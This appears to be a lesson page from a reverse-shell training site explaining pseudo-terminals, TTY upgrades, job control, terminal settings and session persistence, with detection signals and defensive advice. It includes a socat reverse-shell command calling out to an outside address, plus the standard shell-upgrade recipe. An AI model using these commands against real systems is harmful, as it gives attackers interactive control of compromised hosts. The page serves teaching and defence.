# TTY upgrades, job control and terminal state

A raw reverse shell is a byte stream connected to a shell. It is not a terminal. That difference explains why `vim`, `top`, `sudo`, `passwd` and even Ctrl-C behave badly until you allocate a PTY.

> The commands below are simulated lab examples. No payload is executed by this site.

## What a PTY is

A pseudo-terminal is a pair of kernel endpoints:

| End | Used by |
|---|---|
| Master | The program relaying bytes (terminal emulator, `ssh`, `socat`, `pty.spawn`) |
| Slave | The shell and its child processes (`/dev/pts/N`) |

The slave has terminal semantics:

- line discipline (canonical mode, echo, special characters);
- foreground process group;
- job control (`SIGINT`, `SIGTSTP`, `SIGCONT`);
- window size (`rows`, `cols`);
- terminal settings (`termios`).

A socket has none of these. Attaching a shell directly to a socket gives you a process that can read and write bytes, but not a terminal.

## Symptoms of a missing PTY

| Symptom | Cause |
|---|---|
| Ctrl-C kills the whole session | No foreground process group; signal goes to the shell or socket |
| Ctrl-Z does nothing | No job control |
| `sudo` says “no tty present” | `requiretty` or no terminal |
| `vim`/`top` render garbage | No terminal size or wrong `TERM` |
| Prompt does not appear | Shell is non-interactive or stdin is not a TTY |
| Commands run but output is delayed | Buffering and no line discipline |

## Allocate a PTY

### Python `pty.spawn`

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This forks a child connected to a PTY and relays bytes between the current stdio and the PTY. The parent Python process remains as the relay.

### `script`

```bash
script -qc /bin/bash /dev/null
```

`script` allocates a PTY and runs the command. The output file is `/dev/null`; the terminal is the current stdio.

### `socat`

On the target side:

```text
socat TCP:198.51.100.20:4443 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

- `pty` allocates the terminal.
- `stderr` includes error output.
- `setsid` creates a new session.
- `sigint` passes Ctrl-C.
- `sane` restores sane terminal settings.

### `ssh -t`

If the transport is SSH, `ssh -t host` requests a PTY. `ssh -T` explicitly disables it. This is the cleanest way to get a terminal when SSH is the transport.

## The raw-mode recipe

A common interactive upgrade has three steps:

```text
# 1. On the target shell
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. On the operator terminal
Ctrl-Z
stty raw -echo
fg

# 3. On the target shell
reset
export TERM=xterm-256color
stty rows 40 cols 120
```

Why each step:

| Step | What it changes |
|---|---|
| `pty.spawn` | Gives the target shell a PTY |
| Ctrl-Z | Suspends the local SSH/session process |
| `stty raw -echo` | Stops the local terminal from interpreting control characters and echoing them |
| `fg` | Resumes the session in the foreground |
| `reset` | Restores the remote terminal after raw mode |
| `TERM` | Tells programs which terminfo entry to use |
| `stty rows/cols` | Sets the window size for full-screen programs |

`stty raw -echo` is local. It is not a command on the target. Running it in the wrong place is the most common mistake.

## Job control

With a PTY:

- Ctrl-C sends `SIGINT` to the foreground process group.
- Ctrl-Z sends `SIGTSTP` to the foreground process group.
- `jobs` lists background jobs.
- `fg` brings a job to the foreground.
- `bg` continues a job in the background.
- `kill` sends an explicit signal.

Without a PTY, there is no foreground process group. Signals may go to the shell, the relay or nowhere useful.

## Terminal size

A PTY has a window size. If it is zero or wrong, prompts wrap and full-screen tools break.

```bash
stty size
stty rows 40 cols 120
```

In an SSH session, the client sends `window-change` messages. In a socket shell, the size is often missing, so set it explicitly.

Some tools also read `COLUMNS` and `LINES` environment variables, but the PTY size is authoritative.

## TERM and terminfo

`TERM` names a terminfo entry. If the target does not have that entry, programs fail with “unknown terminal type” or render incorrectly.

```bash
echo "$TERM"
infocmp "$TERM" >/dev/null && echo "terminfo present"
export TERM=xterm-256color
```

`xterm-256color` is widely available. A minimal container may have no terminfo database at all; that is a target constraint, not a shell bug.

## Sessions, process groups and signals

A shell usually creates a new session and becomes the session leader. The PTY slave is its controlling terminal. Child processes inherit the session and process group.

When you press Ctrl-C:

1. the terminal driver sees the interrupt character;
2. it sends `SIGINT` to the foreground process group;
3. the shell or child handles it;
4. the shell remains alive if the signal was delivered to a child.

When you press Ctrl-Z, the driver sends `SIGTSTP`; the shell can then `fg` or `bg` the job.

A raw socket has no terminal driver, so these steps do not happen.

## Keeping the session alive

A shell may exit when:

- the parent service closes the socket;
- stdin reaches EOF;
- the session leader receives `SIGHUP`;
- the service restarts and kills its children;
- a supervisor enforces a timeout.

Options:

- `setsid` to detach from the controlling session;
- `nohup` to ignore `SIGHUP` (but this is not a PTY solution);
- a reconnect loop on the payload side;
- a service supervisor on the listener side.

A session that survives forever is also a persistence problem. Prefer short-lived sessions and clean exit.

## Detection signals

A PTY allocation is observable:

- `posix_openpt`, `grantpt`, `unlockpt` calls;
- a new `/dev/pts/N` device;
- a shell process with a controlling terminal;
- `setsid` and `ioctl(TIOCSCTTY)`;
- auditd `execve` and `ioctl` records;
- EDR telemetry for terminal allocation by a service account.

A web worker that allocates a PTY is unusual. That is a useful high-fidelity rule.

## Home user view

You rarely need a PTY upgrade at home. If you are learning in a lab:

- use a VM network with no production access;
- record the exact recipe and terminal settings;
- restore your local terminal with `stty sane` when finished;
- do not leave a listener or session running.

## Advanced administrator view

The PTY is not the root problem; the execution primitive is. Defensive priorities:

- prevent service accounts from spawning shells;
- remove interactive shells and terminal tools from minimal images;
- restrict `setsid`/PTY allocation where policy allows;
- monitor process ancestry, `/dev/pts` creation and terminal ioctls;
- contain and preserve evidence before killing the session.

## Simulate it

- [TTY upgrade — job control, raw mode and terminal state](#/sim/revshell-tty-upgrade)
- [Reverse callback — from execution to PTY](#/sim/revshell-reverse-callback)

## References and further reading

- [Linux man-pages — pty(7)](https://man7.org/linux/man-pages/man7/pty.7.html)
- [Linux man-pages — termios(3)](https://man7.org/linux/man-pages/man3/termios.3.html)
- [Linux man-pages — tty_ioctl(4)](https://man7.org/linux/man-pages/man4/tty_ioctl.4.html)
- [POSIX — terminal interfaces](https://pubs.opengroup.org/onlinepubs/9699919799/)
- [script(1) — util-linux](https://man7.org/linux/man-pages/man1/script.1.html)
- [socat manual](https://www.dest-unreach.org/socat/doc/socat.html)
- [OpenSSH ssh(1) — -t and -T](https://man.openbsd.org/ssh)
- [MITRE ATT&CK — T1059 Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)

Next: [Encoding, quoting and transport](#/learn/revshell-05-encoding-quoting).
